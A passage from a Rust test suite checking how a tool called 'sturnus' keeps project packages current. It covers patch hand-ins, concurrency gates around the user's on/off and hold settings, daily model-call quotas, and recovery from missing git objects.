            (proj.as_str(), "档案已经是最新的（或者看不出落后多少）"),
            ("m-bare", "这件事还没有档案"),
            ("m-hand", "这件事不是一个代码仓库"),
            ("m-none", "没有这件事"),
        ] {
            assert_eq!(post(json!({"do": "update", "id": id})), json!({"ok": false, "msg": why}), "{id}");
        }
        assert_eq!(
            ask("POST", "/api/pack", Some(json!({"do": "update", "id": "m-hand"})), true).1,
            json!({"ok": false, "msg": "This matter is not a repository"})
        );

        // how packages are kept current: saved, and said
        assert_eq!(post(json!({"do": "auto", "mode": "daily"})), json!({"ok": true, "mode": "daily"}));
        assert_eq!(sturnus_base::get(&conf).unwrap()["pack_auto"], "daily");
        assert_eq!(get(&format!("/api/pack?id={proj}"))["auto"]["mode"], "daily");
        assert_eq!(
            post(json!({"do": "auto", "mode": "sometimes"})),
            json!({"ok": false, "msg": "方式只能是 follow、daily 或 off"})
        );
        assert_eq!(
            ask("POST", "/api/pack", Some(json!({"do": "auto"})), true).1,
            json!({"ok": false, "msg": "The mode is one of follow, daily, off"})
        );
        assert_eq!(post(json!({"do": "auto", "mode": "off"})), json!({"ok": true, "mode": "off"}));
        assert_eq!(get(&format!("/api/pack?id={proj}"))["auto"]["state"], "off");
    }));
}

// ---------- a patch a session hands in ----------

#[test]
fn a_patch_a_session_hands_in_is_laid_over_the_package_and_the_session_told_what_came_of_it() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    // (the matter takes the id the matters' part gives a repository it meets, by which a folder finds it)
    let id = sturnus_matters::Matters::mid("repo", &x.roots.of(&s(&x.d)).unwrap());
    x.book
        .tx(|c| {
            c.execute(
                "UPDATE matters SET id = ?, title = 'Proj' WHERE id = 'm-proj'",
                rusqlite::params![id],
            )?;
            Ok(())
        })
        .unwrap();
    let packs: &dyn api::Packs = &x.pack;
    let hand = |v: Value| packs.hand_in(v.as_object().unwrap()).unwrap();
    let patch = json!({"format": "sturnus.package.patch/1", "issues": {"set": [{"id": "i.web", "state": "closed"}]}});
    let folder = s(&x.d.join("core"));
    // (no package yet on that matter)
    assert_eq!(
        hand(json!({"from": "wk-1", "for": folder, "patch": patch})),
        "your patch of Proj was not kept: the project has no package yet to lay it over (hand in the whole file first: amail pack FILE)"
    );
    x.pack
        .store
        .put(&id, &placed(&x.rev), "agent", NOW - DAY)
        .unwrap();
    assert_eq!(
        hand(json!({"from": "wk-1", "for": folder, "patch": patch})),
        "the package of Proj was updated: 1 change (issues ~1)"
    );
    let kept = x.pack.store.get(&id).unwrap().unwrap();
    assert_eq!(
        (kept.doc["issues"][2]["state"].as_str(), kept.by.as_str()),
        (Some("closed"), "wk-1")
    );
    assert_eq!(
        hand(json!({"from": "wk-1", "cwd": s(&x.d), "patch": patch})),
        "the package of Proj is as it was: nothing in what you handed in is new"
    );
    // (a patch not as its form says; one whose package is not as the format says; a folder no matter is of)
    assert_eq!(
        hand(json!({"from": "wk-1", "cwd": s(&x.d), "patch": {"format": "x", "rev": 7}})),
        "your patch of Proj was not kept: it is not as a patch's form says (2 faults)\n- `format` is not \"sturnus.package.patch/1\"\n- `rev` is no text"
    );
    assert_eq!(
        hand(json!({"from": "wk-1", "cwd": s(&x.d),
                    "patch": {"format": "sturnus.package.patch/1", "issues": {"set": [{"id": "i.web", "kind": "bad"}]}}})),
        "your patch of Proj was not kept: the package it makes is not as the format says (1 fault)\n- issues[i.web]: kind 'bad'"
    );
    let elsewhere = w.d.join("elsewhere");
    std::fs::create_dir_all(&elsewhere).unwrap();
    assert_eq!(
        hand(json!({"from": "wk-1", "cwd": s(&elsewhere), "patch": patch})),
        format!(
            "your patch was not kept: {} is in no repository that has a matter on the person's desk yet (one comes to be once they have spoken to a session in it)",
            s(&elsewhere)
        )
    );
    assert_eq!(x.pack.store.events(&id, 10).unwrap().len(), 2);
}

// ---------- what the second independent look found ----------

/// A step is let through to its model, and the person's switch, hold and mode are written, one at a time
/// (`Pack::gate`). A word of theirs being written when a step asks to be let through is waited for, and stops the
/// step; a step being let through when they speak is let through first, and their word, acknowledged after it, finds
/// the request gone out. The day's last place is given once, however many steps ask for it at one moment. (Found in
/// the second review: the switch was read, then the count, then the asking noted, each by itself, so that a word
/// acknowledged in between did not hold, and two steps could both take the last place.)
#[test]
fn a_step_is_let_through_and_the_person_s_word_written_one_at_a_time() {
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::time::{Duration, Instant};

    let _one = serial();
    let w = world();
    let x = set_up(&w);
    let none = r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#;
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", NOW - 2.0 * DAY);
    let wait = |what: &str, until: &dyn Fn() -> bool| {
        let began = Instant::now();
        while !until() {
            assert!(began.elapsed().as_secs() < 30, "{what}");
            std::thread::sleep(Duration::from_millis(20));
        }
    };

    // ---- the person's word is being written: a step that has read its commits waits for it, and stands ----
    let gate = x.pack.gate.clone();
    let theirs = gate.lock().unwrap();
    assert_eq!(x.pack.update(&x.m()).unwrap(), Ok(()));
    std::thread::sleep(Duration::from_millis(700));
    // (it cannot have ended: it is not let through while the gate is the person's)
    assert!(x.pack.running("m-proj"));
    assert!(x.model.asked().is_empty());
    // (what the action writes under the gate)
    assert!(x.pack.store.hold("m-proj", true, "him", NOW).unwrap());
    // (the page of the held project says no update is under way: none has gone to a model)
    let view = x.pack.pack_view("m-proj", false).unwrap().unwrap();
    assert_eq!(
        (&view["held"], &view["auto"]["state"]),
        (&json!(true), &json!("held"))
    );
    assert!(!x.pack.out("m-proj"));
    drop(theirs);
    wait("the step did not end", &|| !x.pack.running("m-proj"));
    assert!(x.model.asked().is_empty());
    assert_eq!(x.pack.today_all(NOW).unwrap(), 0);
    assert!(kinds(&x.events()).iter().all(|k| k.0 != "auto"));
    // (held before the step began: nothing of the project is read at all)
    assert_eq!(
        step(&x.pack, &x.m(), x.model.as_ref(), NOW, true).unwrap(),
        Stepped::Stood
    );
    let act = |p: &Pack, b: Value| p.act(b.as_object().unwrap()).unwrap().0;
    assert!(act(
        &x.pack,
        json!({"do": "hold", "id": "m-proj", "on": false})
    ));

    // ---- a step is being let through: the person's word waits, and finds the request gone out ----
    // (a deck whose clock does something when it is read: a step reads it as it is let through, under the gate)
    type Then = Box<dyn Fn() + Send + Sync>;
    let then: Arc<Mutex<Option<Then>>> = Arc::new(Mutex::new(None));
    let t = then.clone();
    let rec = Arc::new(
        sturnus_matters::Matters::new(x.book.clone(), Some(x.roots.clone()), None, None).unwrap(),
    );
    let pack = Pack::new(
        Store::open(x.book.clone()).unwrap(),
        Arc::new(Desk(rec)),
        Arc::new(move || {
            let f = t.lock().unwrap().take();
            if let Some(f) = f {
                f();
            }
            NOW
        }),
        x.model.clone(),
        x.cfg.clone(),
    );
    let (said, early) = (
        Arc::new(AtomicBool::new(false)),
        Arc::new(AtomicBool::new(false)),
    );
    let speaking: Arc<Mutex<Option<std::thread::JoinHandle<bool>>>> = Arc::new(Mutex::new(None));
    let (p, s2, e2, sp) = (pack.clone(), said.clone(), early.clone(), speaking.clone());
    *then.lock().unwrap() = Some(Box::new(move || {
        let (p, s3) = (p.clone(), s2.clone());
        let h = std::thread::spawn(move || {
            let b = json!({"do": "switch", "on": false});
            let ok = p.act(b.as_object().unwrap()).unwrap().0;
            s3.store(true, Ordering::SeqCst);
            ok
        });
        std::thread::sleep(Duration::from_millis(400));
        e2.store(s2.load(Ordering::SeqCst), Ordering::SeqCst);
        *sp.lock().unwrap() = Some(h);
    }));
    x.model.will(none);
    assert!(matches!(
        step(&pack, &x.m(), x.model.as_ref(), NOW, false).unwrap(),
        Stepped::Done(_)
    ));
    let off = speaking.lock().unwrap().take().unwrap().join().unwrap();
    assert!(off, "the switch was not acknowledged");
    assert!(
        !early.load(Ordering::SeqCst),
        "the switch was acknowledged while a step was being let through"
    );
    assert_eq!(x.cfg.get("pack_on"), json!(false));
    assert_eq!(
        (x.model.asked().len(), pack.today_all(NOW).unwrap()),
        (1, 1)
    );
    // (and with packages off, no step is let through, whoever asks)
    assert_eq!(pack.admit("m-proj", NOW, true).unwrap(), None);
    assert!(act(&pack, json!({"do": "switch", "on": true})));

    // ---- the day's last place is given once ----
    x.set("pack_all_per_day", json!(2));
    let lets: Vec<_> = (0..8)
        .map(|i| {
            let p = pack.clone();
            std::thread::spawn(move || p.admit(&format!("m-{i}"), NOW, false).unwrap())
        })
        .collect();
    let through = lets.into_iter().filter_map(|h| h.join().unwrap()).count();
    assert_eq!((through, pack.today_all(NOW).unwrap()), (1, 2));
    // (a step the person asks for goes past the count, and takes a place like any other)
    assert_eq!(let_at(pack.admit("m-9", NOW, true)), Some(NOW));
    assert_eq!(pack.today_all(NOW).unwrap(), 3);
    x.set("pack_all_per_day", json!(12));
    // (nothing is updated by itself once the person chose so, also for a step already under way; theirs still is)
    x.set("pack_auto", json!("off"));
    assert_eq!(pack.admit("m-proj", NOW, false).unwrap(), None);
    assert_eq!(let_at(pack.admit("m-proj", NOW, true)), Some(NOW));
    assert_eq!(pack.today("m-proj", NOW).unwrap(), 2);
}

/// The moment a step was let through at, or None.
fn let_at(got: anyhow::Result<Option<(f64, i64)>>) -> Option<f64> {
    got.unwrap().map(|a| a.0)
}

/// An asking is of the day it is written in. One let through by the count of a day that turned while it waited for
/// the record is asked anew of the new day's count, and is the new day's: the new day does not have its whole count
/// besides. (Found in the third review: it was written as the day before's, and the next step was let through.)
#[test]
fn an_asking_written_as_the_day_turns_is_the_new_day_s() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    x.set("pack_all_per_day", json!(1));
    let (midnight, _) = auto::day_of(NOW + DAY);
    let rec = Arc::new(
        sturnus_matters::Matters::new(x.book.clone(), Some(x.roots.clone()), None, None).unwrap(),
    );
    // (the clock says a second before midnight when the step comes to be let through, and two seconds after it once
    // the asking is written)
    let calls = Arc::new(Mutex::new(0));
    let c2 = calls.clone();
    let pack = Pack::new(
        Store::open(x.book.clone()).unwrap(),
        Arc::new(Desk(rec)),
        Arc::new(move || {
            let mut n = c2.lock().unwrap();
            *n += 1;
            if *n == 1 {
                midnight - 1.0
            } else {
                midnight + 2.0
            }
        }),
        x.model.clone(),
        x.cfg.clone(),
    );
    assert_eq!(
        let_at(pack.admit("m-proj", midnight - 1.0, false)),
        Some(midnight + 2.0)
    );
    // (one asking in all, and it is the new day's: the next step of the loop's is not let through)
    assert_eq!(
        (
            pack.store.asked_n(None, 0.0).unwrap(),
            pack.today_all(midnight + 2.0).unwrap()
        ),
        (1, 1)
    );
    assert_eq!(let_at(pack.admit("m-other", midnight + 2.0, false)), None);
    // (and a step that comes to be let through as before finds the count used: nothing more is written)
    *calls.lock().unwrap() = 0;
    assert_eq!(let_at(pack.admit("m-third", midnight - 1.0, false)), None);
    assert_eq!(pack.store.asked_n(None, 0.0).unwrap(), 1);
}

/// A step recorded by a deck of before counts for the day its model was asked in, whichever way that deck wrote it:
/// with no moment of asking (its event's own time), or with the moment and no asking in the record. One of this
/// deck names its asking and is counted once. (Found in the third review: a step that wrote the moment was not
/// counted by the deck that replaced its own the same day.)
#[test]
fn a_step_of_a_deck_of_before_counts_for_the_day_it_asked_in() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    let (start, _) = auto::day_of(NOW);
    let put = |matter: &str, at: f64, body: Value| {
        x.book
            .tx(|c| {
                c.execute(
                    "INSERT INTO pk_events (matter, at, kind, by, body) VALUES (?, ?, 'auto', 'sturnus', ?)",
                    rusqlite::params![matter, at, body.to_string()],
                )?;
                Ok(())
            })
            .unwrap();
    };
    // (no moment of asking: of its event's time)
    put("m-a", start + 60.0, json!({"chars": [5, 5]}));
    // (the moment, and no asking: begun before the day turned, asked after it)
    put(
        "m-b",
        start - 30.0,
        json!({"chars": [5, 5], "asked_at": start + 30.0}),
    );
    // (the same, begun and asked the day before)
    put(
        "m-c",
        start - 90.0,
        json!({"chars": [5, 5], "asked_at": start - 60.0}),
    );
    // (one that asked no model)
    put(
        "m-d",
        start + 90.0,
        json!({"chars": [0, 0], "asked_at": start + 90.0}),
    );
    let today = |m: &str| x.pack.today(m, NOW).unwrap();
    assert_eq!(
        (today("m-a"), today("m-b"), today("m-c"), today("m-d")),
        (1, 1, 0, 0)
    );
    assert_eq!(x.pack.today_all(NOW).unwrap(), 2);
    // (a step of this deck: its asking is written, and named in its event)
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", NOW - 2.0 * DAY);
    x.model
        .will(r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#);
    assert!(matches!(
        step(&x.pack, &x.m(), x.model.as_ref(), NOW, false).unwrap(),
        Stepped::Done(_)
    ));
    let ev = x.events();
    assert!(ev[0]["body"]["asked"].as_i64().is_some_and(|n| n > 0));
    assert_eq!((today("m-proj"), x.pack.today_all(NOW).unwrap()), (1, 3));
    x.set("pack_all_per_day", json!(3));
    assert!(x.pack.spent("m-other", NOW).unwrap());
    x.set("pack_all_per_day", json!(4));
    assert!(!x.pack.spent("m-other", NOW).unwrap());
}

/// Every asking of a model is written to the record before the model is asked: a deck started again while the model
/// answers counts it, and an asking that cannot be written is not made. (Found in the second review: an asking under
/// way was in the deck's memory alone, and a deck started again had the day's whole count once more.)
#[test]
fn an_asking_is_on_record_before_the_model_is_asked() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    let none = r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#;
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", NOW - 2.0 * DAY);
    x.set("pack_all_per_day", json!(1));
    let wait = |what: &str, until: &dyn Fn() -> bool| {
        let began = std::time::Instant::now();
        while !until() {
            assert!(began.elapsed().as_secs() < 30, "{what}");
            std::thread::sleep(std::time::Duration::from_millis(20));
        }
    };
    x.model.hold(true);
    x.model.will(none);
    assert_eq!(x.pack.update(&x.m()).unwrap(), Ok(()));
    wait("the step did not reach the model", &|| x.pack.out("m-proj"));
    // (the deck started again while the model answers: another over the same record, with nothing in its memory)
    let rec = Arc::new(
        sturnus_matters::Matters::new(x.book.clone(), Some(x.roots.clone()), None, None).unwrap(),
    );
    let again = Pack::new(
        Store::open(x.book.clone()).unwrap(),
        Arc::new(Desk(rec)),
        Arc::new(|| NOW),
        x.model.clone(),
        x.cfg.clone(),
    );
    assert!(!again.out("m-proj"));
    assert_eq!(
        (
            again.today("m-proj", NOW).unwrap(),
            again.today_all(NOW).unwrap()
        ),
        (1, 1)
    );
    assert!(again.spent("m-other", NOW).unwrap());
    assert_eq!(again.admit("m-other", NOW, false).unwrap(), None);
    x.model.hold(false);
    wait("the step did not end", &|| !x.pack.running("m-proj"));
    assert!(!x.pack.out("m-proj"));
    // (its event is of the asking that was written: counted once, by both)
    let ev = x.events();
    assert_eq!(
        (kinds(&ev)[0].0.as_str(), &ev[0]["body"]["asked_at"]),
        ("auto", &json!(NOW))
    );
    assert_eq!(
        (
            x.pack.today_all(NOW).unwrap(),
            again.today_all(NOW).unwrap()
        ),
        (1, 1)
    );

    // an asking that cannot be written is not made
    write(
        &x.d,
        "core/lib.rs",
        "pub fn a() {}\npub fn b() {}\npub fn c() {}\n",
    );
    commit_all(&x.d, "C", NOW - DAY);
    x.book
        .tx(|c| {
            c.execute_batch(
                "CREATE TRIGGER full BEFORE INSERT ON pk_asked BEGIN SELECT RAISE(FAIL, 'database or disk is full'); END;",
            )?;
            Ok(())
        })
        .unwrap();
    x.model.will(none);
    assert!(step(&x.pack, &x.m(), x.model.as_ref(), NOW, true).is_err());
    assert_eq!(x.model.asked().len(), 1);
    assert_eq!(x.pack.today_all(NOW).unwrap(), 1);
    assert!(!x.pack.out("m-proj"));
    x.book
        .tx(|c| {
            c.execute_batch("DROP TRIGGER full;")?;
            Ok(())
        })
        .unwrap();
    assert!(matches!(
        step(&x.pack, &x.m(), x.model.as_ref(), NOW, true).unwrap(),
        Stepped::Done(_)
    ));
    assert_eq!(
        (x.model.asked().len(), x.pack.today_all(NOW).unwrap()),
        (2, 2)
    );
}

/// Packages are on only once that is saved: a switch that could not be written does not let the deck spend while the
/// page, and the deck started again, still say off. Off holds in the running deck whether or not it was saved. (Found
/// in the second review: the running deck was switched on first and the saving tried after.)
#[test]
fn packages_are_on_only_once_that_is_saved() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", NOW - 2.0 * DAY);
    let act = |b: Value| x.pack.act(b.as_object().unwrap());
    let file = w.d.join("config.json");
    assert!(act(json!({"do": "switch", "on": false})).unwrap().0);
    // (the settings cannot be saved: what is written first, beside the file, is in the way)
    let tmp = w.d.join(format!("config.json.{}.tmp", std::process::id()));
    std::fs::create_dir(&tmp).unwrap();
    assert!(act(json!({"do": "switch", "on": true})).is_err());
    assert_eq!(x.cfg.get("pack_on"), json!(false));
    assert_eq!(
        step(&x.pack, &x.m(), x.model.as_ref(), NOW, true).unwrap(),
        Stepped::Stood
    );
    assert_eq!(x.pack.admit("m-proj", NOW, true).unwrap(), None);
    assert!(x.model.asked().is_empty());
    assert_eq!(Config::load_at(&file).get("pack_on"), json!(false));
    std::fs::remove_dir(&tmp).unwrap();
    assert!(act(json!({"do": "switch", "on": true})).unwrap().0);
    assert_eq!(
        (x.cfg.get("pack_on"), Config::load_at(&file).get("pack_on")),
        (json!(true), json!(true))
    );
    // (off that could not be saved: said, and it holds in the running deck all the same)
    std::fs::create_dir(&tmp).unwrap();
    assert!(act(json!({"do": "switch", "on": false})).is_err());
    assert_eq!(x.cfg.get("pack_on"), json!(false));
    assert_eq!(x.pack.admit("m-proj", NOW, true).unwrap(), None);
    std::fs::remove_dir(&tmp).unwrap();
}

/// A step that stood did nothing, and begins no daily run: a project held as its first step of the day was about to
/// ask is, followed again, due as it was. (Found in the second review: the run was marked as begun before the step
/// did anything, and the mark stayed when the step stood.)
#[test]
fn a_step_that_stood_begins_no_daily_run() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    x.set("pack_auto", json!("daily"));
    let none = r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#;
    let (start, hour) = auto::day_of(NOW + 3.0 * DAY);
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", start - DAY);
    x.at(hour + 60.0);
    assert_eq!(x.standing().state, "due");
    // (the person's word is being written as the loop's step would be let through)
    let gate = x.pack.gate.clone();
    let theirs = gate.lock().unwrap();
    let p = x.pack.clone();
    let passing = std::thread::spawn(move || p.pass());
    let began = std::time::Instant::now();
    while !x.pack.runs.lock().unwrap().contains_key("m-proj") {
        assert!(began.elapsed().as_secs() < 30, "the loop took no step");
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
    assert!(
        x.pack
            .store
            .hold("m-proj", true, "him", hour + 60.0)
            .unwrap()
    );
    drop(theirs);
    passing.join().unwrap();
    assert!(x.model.asked().is_empty());
    assert!(!x.pack.runs.lock().unwrap().contains_key("m-proj"));
    // (followed again: due as before, and the run begins with a step that asks)
    assert!(
        x.pack
            .store
            .hold("m-proj", false, "him", hour + 90.0)
            .unwrap()
    );
    assert_eq!(x.standing().state, "due");
    x.model.will(none);
    x.pack.pass();
    assert_eq!(x.model.asked().len(), 1);
    assert!(x.pack.runs.lock().unwrap().contains_key("m-proj"));

    // ---- a run that has taken a step is not ended by one that stood ----
    // (more was committed; the run goes on with it, and the person holds the project as that step would be let
    // through)
    write(
        &x.d,
        "core/lib.rs",
        "pub fn a() {}\npub fn b() {}\npub fn c() {}\n",
    );
    commit_all(&x.d, "C", start - DAY + 60.0);
    assert_eq!(x.standing().state, "due");
    let theirs = gate.lock().unwrap();
    let p = x.pack.clone();
    let passing = std::thread::spawn(move || p.pass());
    let began = std::time::Instant::now();
    while !x.pack.running("m-proj") {
        assert!(began.elapsed().as_secs() < 30, "the loop took no step");
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
    assert!(
        x.pack
            .store
            .hold("m-proj", true, "him", hour + 120.0)
            .unwrap()
    );
    drop(theirs);
    passing.join().unwrap();
    assert_eq!(x.model.asked().len(), 1);
    assert!(x.pack.runs.lock().unwrap().contains_key("m-proj"));
    // (followed again the same day: the run goes on, where without it the next step would wait for tomorrow)
    assert!(
        x.pack
            .store
            .hold("m-proj", false, "him", hour + 150.0)
            .unwrap()
    );
    assert_eq!(x.standing().state, "due");
    x.model.will(none);
    x.pack.pass();
    assert_eq!(x.model.asked().len(), 2);
}

// ---------- what the first independent look found ----------

/// A model of the test's own that, while it is asked, has someone else change the package (or drop it), then answers.
struct Meanwhile {
    store: Store,
    drop: bool,
    answer: String,
    asked: Mutex<usize>,
}

impl api::Model for Meanwhile {
    fn ask(&self, _: &str, _: &str, _: &api::Ask) -> anyhow::Result<String> {
        *self.asked.lock().unwrap() += 1;
        if self.drop {
            self.store.drop("m-proj", "him", NOW - 10.0)?;
        } else {
            let mut doc = self.store.get("m-proj")?.unwrap().doc;
            doc["issues"][1]["state"] = json!("closed");
            assert!(matches!(
                self.store.put("m-proj", &doc, "wk-9", NOW - 10.0)?,
                Put::Taken { n: 1, .. }
            ));
        }
        Ok(self.answer.clone())
    }
    fn can_search(&self, _: &str) -> bool {
        false
    }
}

fn kinds(ev: &[Value]) -> Vec<(String, String)> {
    ev.iter()
        .map(|e| {
            (
                e["kind"].as_str().unwrap().to_string(),
                e["by"].as_str().unwrap().to_string(),
            )
        })
        .collect()
}

/// A step reads the package, asks a model (minutes, it may be) and puts what it made of what it read: a session's
/// hand-in, or a drop, that lands in between is not undone. The step says so in its event, without the mark that would
/// keep the loop from looking again; a package that is gone gets no event at all.
#[test]
fn a_step_does_not_undo_what_was_handed_in_while_the_model_was_answering() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", NOW - 2.0 * DAY);
    let model = Meanwhile {
        store: x.pack.store.clone(),
        drop: false,
        answer: PATCH_ANSWER.into(),
        asked: Mutex::new(0),
    };
    let Stepped::Moved(b) = step(&x.pack, &x.m(), &model, NOW, false).unwrap() else {
        panic!()
    };
    assert_eq!(b["failed"], auto::MOVED);
    assert_eq!(
        auto::MOVED,
        "the package was changed while this step was under way: what it made was not laid over it"
    );
    // (what was handed in meanwhile stands, and rev with it; the step made nothing of its own)
    let mut want = placed(&x.rev);
    want["issues"][1]["state"] = json!("closed");
    assert_eq!(x.kept(), want);
    assert_eq!(
        kinds(&x.events()),
        [
            ("auto".into(), "sturnus".into()),
            ("put".into(), "wk-9".into()),
            ("put".into(), "agent".into())
        ]
    );
    assert_eq!(x.events()[0]["body"], b);
    // (the call is one of the day's; the state is not marked, so the loop looks again)
    assert!(b["chars"][0].as_u64().unwrap() > 0);
    assert_eq!(x.pack.today("m-proj", NOW).unwrap(), 1);
    assert!(x.pack.store.tried("m-proj").unwrap().is_none());
    assert_eq!(x.standing().state, "due");

    // a package dropped while the model answered does not come back, and no event is written for it
    let model = Meanwhile {
        drop: true,
        ..model
    };
    let n = x.events().len();
    assert!(matches!(
        step(&x.pack, &x.m(), &model, NOW, false).unwrap(),
        Stepped::Moved(_)
    ));
    assert!(x.pack.store.get("m-proj").unwrap().is_none());
    let ev = x.events();
    assert_eq!((ev.len(), ev[0]["kind"].as_str()), (n + 1, Some("drop")));

    // (the store's own word: a put made from a package that is no longer the one there writes nothing)
    let doc = placed(&x.rev);
    x.pack.store.put("m-proj", &doc, "agent", NOW).unwrap();
    let read = x.pack.store.get("m-proj").unwrap().unwrap().doc;
    let mut later = read.clone();
    later["parts"][1]["does"] = json!("画出页面，改过。");
    x.pack
        .store
        .put("m-proj", &later, "wk-9", NOW + 1.0)
        .unwrap();
    let mut mine = read.clone();
    mine["issues"][0]["state"] = json!("closed");
    assert_eq!(
        x.pack
            .store
            .put_as("m-proj", &mine, "x", NOW + 2.0, None, &[], Some(&read))
            .unwrap(),
        Put::Moved
    );
    assert_eq!(x.kept(), later);
    assert!(matches!(
        x.pack
            .store
            .put_as("m-proj", &mine, "x", NOW + 2.0, None, &[], Some(&later))
            .unwrap(),
        Put::Taken { .. }
    ));
}

/// A patch handed in (by a session's mail, or the page's `do: patch`) is laid over the package as it is read: when the
/// package changes between that reading and the writing, the patch is laid again over what is there now, once; a
/// second time, the sender is told to hand it in again. Nothing handed in meanwhile is undone.
#[test]
fn a_patch_is_laid_again_over_a_package_that_changed_meanwhile_and_never_undoes_it() {
    use sturnus_deck::web::Reply;
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    let id = sturnus_matters::Matters::mid("repo", &x.roots.of(&s(&x.d)).unwrap());
    x.book
        .tx(|c| {
            c.execute(
                "UPDATE matters SET id = ?, title = 'Proj' WHERE id = 'm-proj'",
                rusqlite::params![id],
            )?;
            Ok(())
        })
        .unwrap();
    x.pack
        .store
        .put(&id, &placed(&x.rev), "agent", NOW - DAY)
        .unwrap();
    // (the deck's clock is read between the reading and the writing: this one has someone else put the package then,
    // so many times)
    let times = Arc::new(Mutex::new(0usize));
    let (t, store, mid) = (times.clone(), x.pack.store.clone(), id.clone());
    let k = Arc::new(Mutex::new(0usize));
    let clock = move || {
        let mut left = t.lock().unwrap();
        if *left > 0 {
            *left -= 1;
            let mut kk = k.lock().unwrap();
            *kk += 1;
            let mut doc = store.get(&mid).unwrap().unwrap().doc;
            doc["issues"][0]["note"] = json!(format!("别人改的 {kk}"));
            store.put(&mid, &doc, "other", NOW).unwrap();
        }
        NOW
    };
    let pack = Pack {
        clock: Arc::new(clock),
        ..x.pack.clone()
    };
    let packs: &dyn api::Packs = &pack;
    let folder = s(&x.d);
    let patch = |iss: &str| json!({"format": "sturnus.package.patch/1", "issues": {"set": [{"id": iss, "state": "closed"}]}});
    let hand = |v: Value| packs.hand_in(v.as_object().unwrap()).unwrap();
    let issue = |k: usize| x.pack.store.get(&id).unwrap().unwrap().doc["issues"][k].clone();

    // changed once meanwhile: laid again, and both stand
    *times.lock().unwrap() = 1;
    assert_eq!(
        hand(json!({"from": "wk-1", "cwd": folder, "patch": patch("i.web")})),
        "the package of Proj was updated: 1 change (issues ~1)"
    );
    assert_eq!(
        (issue(0)["note"].as_str(), issue(2)["state"].as_str()),
        (Some("别人改的 1"), Some("closed"))
    );
    // changed at both tries: not kept, and said
    *times.lock().unwrap() = 2;
    assert_eq!(
        hand(json!({"from": "wk-1", "cwd": folder, "patch": patch("i.slow")})),
        "your patch of Proj was not kept: the package was being changed at the same moment; hand it in again"
    );
    assert_eq!(
        (issue(0)["note"].as_str(), issue(0)["state"].as_str()),
        (Some("别人改的 3"), Some("open"))
    );

    // the page's `do: patch` the same
    let act = |b: Value| pack.act(b.as_object().unwrap()).unwrap();
    *times.lock().unwrap() = 1;
    let (ok, reply) = act(json!({"do": "patch", "id": id, "patch": patch("i.all"), "by": "him"}));
    assert!(ok);
    assert!(matches!(reply, Reply::Data(d) if d["n"] == 1));
    assert_eq!(
        (issue(0)["note"].as_str(), issue(1)["state"].as_str()),
        (Some("别人改的 4"), Some("closed"))
    );
    *times.lock().unwrap() = 2;
    let (ok, reply) = act(json!({"do": "patch", "id": id, "patch": patch("i.slow"), "by": "him"}));
    assert!(!ok);
    assert!(
        matches!(&reply, Reply::Msg(m) if m == "补丁没有保存：档案同时在被别的修改改动，请再交一次")
    );
    assert_eq!(issue(0)["state"], "open");
    // (a whole document handed in replaces whatever is there, as before)
    *times.lock().unwrap() = 1;
    let (ok, _) = act(json!({"do": "put", "id": id, "doc": placed(&x.rev), "by": "him"}));
    assert!(ok);
    assert_eq!(x.pack.store.get(&id).unwrap().unwrap().doc, {
        let mut d = placed(&x.rev);
        d["format"] = json!("sturnus.package/2");
        d
    });
}

/// The object file of OBJ (a whole name) taken away from the repository D, as a broken or partial copy has it.
fn lose(d: &Path, obj: &str) {
    std::fs::remove_file(d.join(".git/objects").join(&obj[..2]).join(&obj[2..])).unwrap();
}

/// What git did not say is not "nothing changed": a step whose git could not say which files the commits changed keeps
/// nothing and moves no `rev` over commits nobody looked at; `behind` says it cannot tell, never "level" or "0 files".
#[test]
fn what_git_did_not_say_is_not_taken_for_nothing_changed() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", NOW - 2.0 * DAY);
    // (the file's new content is not there: the names of what changed can be said, its lines cannot)
    let blob = git(&x.d, &["rev-parse", "HEAD:core/lib.rs"], NOW);
    lose(&x.d, &blob);
    let o = outline_of(&s(&x.d), &x.kept(), &full(&x.d, &x.rev), "HEAD");
    assert!(o.broken && o.files == 0, "{o:?}");
    let Stepped::Failed(b) = step(&x.pack, &x.m(), x.model.as_ref(), NOW, false).unwrap() else {
        panic!()
    };
    assert_eq!(
        b["failed"],
        "git did not say what changed in the commits after rev"
    );
    assert_eq!(x.kept()["about"]["rev"], x.rev);
    assert!(x.model.asked().is_empty());

    // how far behind, when git cannot count the commits (one in the middle is not there) or name the files (the head's
    // tree is not there): not known, and nothing that reads as a count
    let w2 = world();
    let (d2, rev2) = repo(&w2);
    for k in 0..3 {
        write(&d2, "core/lib.rs", &format!("pub fn a{k}() {{}}\n"));
        commit_all(&d2, &format!("K{k}"), NOW - DAY + k as f64);
    }
    let b2 = |doc: &Value| sturnus_deck::package::behind::behind(&s(&d2), doc, NOW, true);
    assert_eq!(b2(&placed(&rev2))["commits"], 3);
    lose(&d2, &git(&d2, &["rev-parse", "HEAD~2"], NOW));
    assert_eq!(b2(&placed(&rev2)), json!({"rev": rev2, "known": false}));
    let w3 = world();
    let (d3, rev3) = repo(&w3);
